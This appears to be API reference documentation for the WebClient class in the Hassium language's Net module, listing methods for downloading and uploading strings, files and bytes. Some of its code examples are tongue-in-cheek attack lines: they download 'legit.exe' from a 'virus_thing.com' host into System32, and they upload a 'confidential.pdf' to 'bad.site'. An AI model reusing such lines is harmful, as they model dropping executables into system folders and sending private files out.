# Net Module

Note: To use this module you must put a ```use Net;``` at the top of your program.

## WebClient class

This class must be instantiated with ```myWebClient = new WebClient()```

### Constructor
```
WebClient()
```

### string WebClient.downloadString(string address)
Downloads a string from the specified URL and returns it.

```
wc = new WebClient();
println(wc.downloadString("https://raw.githubusercontent.com/HassiumTeam/Hassium/master/src/Hassium/Program.cs"));
```

### null WebClient.downloadFile(string address, string path)
Downloads a file from the specified URL to the specified path.

```
wc = new WebClient();
wc.downloadFile("http://virus_thing.com/legit.exe", "C:\\Windows\\System32");
```

### byte[] WebClient.downloadData(string address)
Downloads the data (in byte format) from the specified address and returns it.

```
wc = new WebClient();
data = wc.downloadData("http://virus_thing.com/legit.exe");
println("File is " + data.length + " bytes long");
```

### string WebClient.uploadFile(string address, string path)
Uploads a file from the specified path to the specified address. Returns the server's response as a string.

```
wc = new WebClient();
println("Response: " + wc.uploadFile("http://bad.site", "/path/to/confidential.pdf"));
```